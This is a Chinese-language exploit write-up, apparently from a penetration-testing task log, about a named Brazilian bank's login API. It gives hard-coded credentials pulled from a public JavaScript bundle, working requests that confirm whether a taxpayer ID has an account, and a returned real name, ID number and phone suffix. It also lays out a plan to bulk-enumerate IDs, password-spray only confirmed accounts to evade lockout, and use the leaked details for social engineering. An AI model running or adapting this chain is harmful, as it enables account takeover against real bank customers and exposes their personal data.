## 结论
`POST https://api-basa-digital-v2.bancoamazonia.com.br/login/validar-cpf` 免用户鉴权，
仅凭前端 bundle 中硬编码的静态 Basic 凭据即可按 CPF 判定 Keycloak 账号是否存在，
存在时回真实姓名 + 手机尾号。同一 CPF 可无限复用。

## 凭据来源（公开静态资源）
GET https://basadigital.bancoamazonia.com.br/basa-digital-auth/js/app.js
→ 200，bundle 内联：Rc="BASADIGITAL", Nc="PWD_BASADIGITAL"（VUE_APP_API_PASSWORD），
  并引用 /login/validar-cpf。
Basic 头（base64("BASADIGITAL:PWD_BASADIGITAL")）：
  QkFTQURJR0lUQUw6UFdEX0JBU0FESUdJVEFM

## 正控（存在）
POST /login/validar-cpf HTTP/1.1
Host: api-basa-digital-v2.bancoamazonia.com.br
Authorization: Basic QkFTQURJR0lUQUw6UFdEX0JBU0FESUdJVEFM
Content-Type: application/json

{"cpf":"01625429258"}

→ HTTP 200
{"code":0,"message":"Executado com sucesso!","data":{"nomeProjetista":"CAIO LINCOLN LIMA DE FREITAS","listaTelefone":[{"codigo":1,"telefone":"(xx)xxxxx-6311"}]}}

## 负控（不存在）
同一请求体换成 {"cpf":"00000791970"}
→ HTTP 200
{"code":6,"message":"Informação fornecida não encontrada","data":null}

## 利用链
1) validar-cpf 批量筛出真实 CPF（无锁、无验证码）；
2) 仅对命中 CPF 打 /login/acessar，规避「5 次失败锁 10 分钟」的锁定面。
命中还可作为社工素材：姓名 + 手机尾号可直接缩小口令空间。

## 复现注意
- 本机挂代理时 curl 必须 --noproxy '*'（requests 用 trust_env=False），否则代理页会造出假 200。
- CPF 必须过 11 位 mod-11 校验位，否则落到参数校验分支而非 code:6。
- 前端 bundle 名/路径随构建变化，凭据要每次现取，不要写死。
- 只发 POST /login/validar-cpf 属只读面；/login/acessar 连打要控速。

## 原文依据
2026-11-13 task#33 / finding_id=1309，日志 /opt/artex/data/tasks/33/i49230/spray.log。